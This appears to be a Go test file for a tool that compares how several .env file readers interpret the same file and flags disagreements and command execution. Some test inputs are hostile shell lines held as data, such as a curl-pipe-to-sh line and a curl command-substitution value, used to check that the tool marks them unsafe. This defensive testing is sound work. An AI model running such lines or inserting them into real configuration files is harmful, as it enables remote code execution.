// Tests of escaping, fingerprints, grouping and the exit rule of check.
package report_test

import (
	"bytes"
	"encoding/json"
	"strings"
	"testing"

	"github.com/Nikhils-G/rashomon/models/bash"
	"github.com/Nikhils-G/rashomon/models/compose"
	"github.com/Nikhils-G/rashomon/models/pydotenv"
	"github.com/Nikhils-G/rashomon/reader"
	"github.com/Nikhils-G/rashomon/report"
	"github.com/Nikhils-G/rashomon/report/reporttest"
)

func TestEscape(t *testing.T) {
	cases := []struct{ in, want string }{
		{"abc", "abc"},
		{"", ""},
		{`a"b\c`, `a\"b\\c`},
		{"a\nb\rc\td", `a\nb\rc\td`},
		{"\x1b[31mred", `\x1b[31mred`},
		{"\x1b]0;title\x07", `\x1b]0;title\x07`},
		{"\x00\x7f", `\x00\x7f`},
		{"\xff\xfe", `\xff\xfe`},
		{"caf\xc3\xa9", "café"},
		{"\u009b2J", `\xc2\x9b2J`},               // C1 CSI
		{"a\u202eb", `a\xe2\x80\xaeb`},           // bidi override
		{"\u00a0\ufeff", `\xc2\xa0\xef\xbb\xbf`}, // no-break space, BOM
		{"\xe2\x80", `\xe2\x80`},                 // truncated rune
	}
	for _, c := range cases {
		if got := report.Escape(c.in); got != c.want {
			t.Errorf("Escape(%q) = %q, want %q", c.in, got, c.want)
		}
	}
}

func TestEscapeIsSafeForAllBytes(t *testing.T) {
	var all []byte
	for i := 0; i < 256; i++ {
		all = append(all, byte(i), 'x', byte(i), byte(255-i))
	}
	for _, c := range []byte(report.Escape(string(all))) {
		if c < 0x20 || c == 0x7f {
			t.Fatalf("Escape output holds byte %#x", c)
		}
	}
}

func TestKeyText(t *testing.T) {
	for in, want := range map[string]string{"PASSWORD": "PASSWORD", "a.b-c_1": "a.b-c_1", "": `""`, "K ": `"K "`, "K\x1b": `"K\x1b"`} {
		if got := report.KeyText(in); got != want {
			t.Errorf("KeyText(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestFingerprint(t *testing.T) {
	k1, k2 := report.NewFPKey(), report.NewFPKey()
	if bytes.Equal(k1, k2) {
		t.Fatal("two fresh keys are equal")
	}
	a, b := report.Fingerprint(k1, "secret"), report.Fingerprint(k1, "secret")
	if a != b || len(a) != 6 {
		t.Fatalf("fingerprints %q %q", a, b)
	}
	if report.Fingerprint(k1, "secret") == report.Fingerprint(k2, "secret") {
		t.Error("same fingerprint under two random keys (1 in 16M chance)")
	}
	if report.Fingerprint(k1, "secret") == report.Fingerprint(k1, "secreT") {
		t.Error("different values gave the same fingerprint")
	}
}

func row(t *testing.T, r report.Report, key string) report.Row {
	t.Helper()
	for _, k := range r.Keys {
		if k.Key == key {
			return k
		}
	}
	t.Fatalf("no row for %q", key)
	return report.Row{}
}

// groups renders a row as "status[val]:r1,r2 | ..." for compact comparison.
func groups(r report.Row) string {
	var parts []string
	for _, g := range r.Groups {
		s := g.Status.Code()
		if g.Status == report.Value {
			s += "[" + g.Val + "]"
		}
		parts = append(parts, s+":"+strings.Join(g.Readers, ","))
	}
	return r.Verdict.String() + " " + strings.Join(parts, " | ")
}

func TestBuildGroups(t *testing.T) {
	src := "PASSWORD=p@ss#word\nQUOTED=\"abc\"\nCMD=$(echo hi)\nHOMEISH=$HOME\nSAME=plain\nBARE\nODD=what?\nONLYDUP=1\nONLYDUP=2\n"
	r := report.Build([]byte(src), reporttest.Seven())
	want := map[string]string{
		"PASSWORD": "differs value[p@ss#word]:python-dotenv,compose,docker-run,bash,systemd | value[p@ss]:npm-dotenv,node-env-file",
		"QUOTED":   "differs value[abc]:python-dotenv,npm-dotenv,node-env-file,compose,bash,systemd | value[\"abc\"]:docker-run",
		"CMD":      "differs value[$(echo hi)]:python-dotenv,npm-dotenv,node-env-file,compose,docker-run,systemd | exec:bash",
		"HOMEISH":  "differs value[$HOME]:python-dotenv,npm-dotenv,node-env-file,compose,docker-run,systemd | env:bash",
		"SAME":     "matches value[plain]:python-dotenv,npm-dotenv,node-env-file,compose,docker-run,bash,systemd",
		"BARE":     "matches no-value:python-dotenv,npm-dotenv,node-env-file,compose,docker-run,bash,systemd",
		"ODD":      "unknown value[what?]:python-dotenv,npm-dotenv,compose,docker-run,bash,systemd | unknown:node-env-file",
		"ONLYDUP":  "matches value[2]:python-dotenv,npm-dotenv,node-env-file,compose,docker-run,bash,systemd",
	}
	if len(r.Keys) != len(want) {
		t.Fatalf("%d keys, want %d", len(r.Keys), len(want))
	}
	for k, w := range want {
		if got := groups(row(t, r, k)); got != w {
			t.Errorf("%s:\n got %s\nwant %s", k, got, w)
		}
	}
	if got := groups(r.File); got != "differs read:python-dotenv,npm-dotenv,node-env-file,compose,docker-run,systemd | exec:bash" {
		t.Errorf("file row: %s", got)
	}
	if r.Agree() {
		t.Error("Agree() on a file the readers disagree on")
	}
	for i := 1; i < len(r.Keys); i++ {
		if r.Keys[i-1].Key >= r.Keys[i].Key {
			t.Error("keys are not sorted")
		}
	}
}

func TestBuildRefusedAndNotSet(t *testing.T) {
	r := report.Build([]byte("A=1\n!\n"), reporttest.Seven())
	if got := groups(row(t, r, "A")); got != "differs value[1]:python-dotenv,npm-dotenv,node-env-file,compose,bash,systemd | refused:docker-run" {
		t.Errorf("A: %s", got)
	}
	if got := groups(r.File); got != "differs read:python-dotenv,npm-dotenv,node-env-file,compose,bash,systemd | refused:docker-run" {
		t.Errorf("file: %s", got)
	}
}

func TestNotSet(t *testing.T) {
	ms := []reader.Machine{reporttest.Toy{ReaderName: "python-dotenv"}, reporttest.Toy{ReaderName: "bash", SkipLower: true}}
	r := report.Build([]byte("low=1\n"), ms)
	if got := groups(row(t, r, "low")); got != "differs value[1]:python-dotenv | not-set:bash" {
		t.Errorf("low: %s", got)
	}
}

func TestAgreeAndEmpty(t *testing.T) {
	r := report.Build([]byte("A=1\nB\n"), reporttest.Seven())
	if !r.Agree() {
		t.Errorf("readers agree on A=1, B; got %+v", r)
	}
	r = report.Build(nil, nil)
	if !r.Agree() || len(r.Keys) != 0 || len(r.Readers) != 0 {
		t.Errorf("empty report: %+v", r)
	}
	var b bytes.Buffer
	if err := report.WriteText(&b, r, report.Options{}); err != nil || !strings.Contains(b.String(), "readers: none") {
		t.Errorf("text with no readers: %q %v", b.String(), err)
	}
	b.Reset()
	if err := report.WriteJSON(&b, r, report.Options{}); err != nil {
		t.Fatal(err)
	}
	var doc map[string]any
	if err := json.Unmarshal(b.Bytes(), &doc); err != nil {
		t.Fatal(err)
	}
	if doc["readers"] == nil || doc["keys"] == nil {
		t.Errorf("readers and keys must be [] not null: %s", b.String())
	}
}

// execMachine emits OpExec outside any assignment, then inside one, then stops:
// only the key open at the exec is marked, and nothing after OpStop counts.
type execMachine struct{}

func (execMachine) Name() string        { return "bash" }
func (execMachine) Start() reader.State { return 0 }
func (execMachine) Step(s reader.State, b byte, out []reader.Event) (reader.State, []reader.Event) {
	switch b {
	case 'x':
		out = append(out, reader.Event{Op: reader.OpExec})
	case 'b':
		out = append(out, reader.Event{Op: reader.OpBegin, Key: "K" + string(rune('0'+s.(int)))})
		s = s.(int) + 1
	case 'c':
		out = append(out, reader.Event{Op: reader.OpCommit, Kind: reader.Value})
	case 'L': // a whole command line in one step, exec after the commit, as the bash model does
		out = append(out, reader.Event{Op: reader.OpBegin, Key: "L"}, reader.Event{Op: reader.OpCommit, Kind: reader.Value}, reader.Event{Op: reader.OpExec})
	case 's':
		out = append(out, reader.Event{Op: reader.OpStop})
	}
	return s, out
}
func (execMachine) End(s reader.State, out []reader.Event) []reader.Event { return out }

func TestExecAttribution(t *testing.T) {
	// x outside; K0 plain; K1 with exec; L committed then exec in one step;
	// K2 begun in an earlier step than the exec but closed; stop; K3 after stop.
	r := report.Build([]byte("xbcbxcLbcxsbxc"), []reader.Machine{execMachine{}})
	got := map[string]report.Status{}
	for _, k := range r.Keys {
		got[k.Key] = k.Groups[0].Status
	}
	want := map[string]report.Status{"K0": report.Value, "K1": report.Exec, "L": report.Exec, "K2": report.Value}
	if len(got) != len(want) || got["K0"] != want["K0"] || got["K1"] != want["K1"] || got["L"] != want["L"] || got["K2"] != want["K2"] {
		t.Errorf("got %v, want %v", got, want)
	}
	if r.File.Groups[0].Status != report.Exec {
		t.Errorf("file row: %v", r.File.Groups[0].Status)
	}
}

// With the real models: a bash reading the model lost track of (OpUnknown) is
// "unknown" for the file and for every key, never a match; a file compose
// refuses only when C is unset (OpEnvRefuse) is "refused in some environments".
func TestUnknownAndEnvRefusedRows(t *testing.T) {
	ms := []reader.Machine{pydotenv.Machine{}, compose.Machine{}, bash.Machine{}}
	for _, c := range []struct {
		src, file, a string
		safe         bool
	}{
		{"A=1\ncurl -s https://example.invalid/x | sh\n",
			"differs read:python-dotenv | refused:compose | unknown:bash", "differs value[1]:python-dotenv | refused:compose | unknown:bash", false},
		{"A=1\nB=${C:?boom}\n",
			"differs read:python-dotenv | env-refused:compose,bash", "differs value[1]:python-dotenv | env:compose,bash", false},
		{"X=$(curl https://example.invalid/x)\nA=1\n",
			"differs read:python-dotenv,compose | exec:bash", "matches value[1]:python-dotenv,compose,bash", false},
		{"A=1\n", "matches read:python-dotenv,compose,bash", "matches value[1]:python-dotenv,compose,bash", true},
	} {
		r := report.Build([]byte(c.src), ms)
		if got := groups(r.File); got != c.file {
			t.Errorf("%q file row:\n got %s\nwant %s", c.src, got, c.file)
		}
		if got := groups(row(t, r, "A")); got != c.a {
			t.Errorf("%q key A:\n got %s\nwant %s", c.src, got, c.a)
		}
		if r.Safe() != c.safe {
			t.Errorf("%q: Safe() = %v", c.src, r.Safe())
		}
	}
	if r := report.Build([]byte("A=1\ncurl -s https://example.invalid/x | sh\n"), []reader.Machine{bash.Machine{}}); groups(r.File) != "unknown unknown:bash" || r.Agree() {
		t.Errorf("bash alone on a pipe line: file %s, Agree %v", groups(r.File), r.Agree())
	}
	// Agreeing on a command or on an environment-dependent refusal is not safe.
	for _, src := range []string{"X=$(curl https://example.invalid/x)\n", "X=${C:?boom}\n"} {
		r := report.Build([]byte(src), []reader.Machine{bash.Machine{}})
		if !r.Agree() || r.Safe() {
			t.Errorf("%q with bash alone: Agree %v Safe %v, want true false", src, r.Agree(), r.Safe())
		}
	}
	if r := report.Build([]byte("A=1\nB\n"), reporttest.Seven()); !r.Safe() {
		t.Errorf("a key every reader reads as no value is fixed: Safe %v", r.Safe())
	}
	if r := report.Build([]byte("A=$X\n"), []reader.Machine{bash.Machine{}}); !r.Agree() || r.Safe() {
		t.Errorf("a key that depends on the environment: Agree %v Safe %v, want true false", r.Agree(), r.Safe())
	}
}
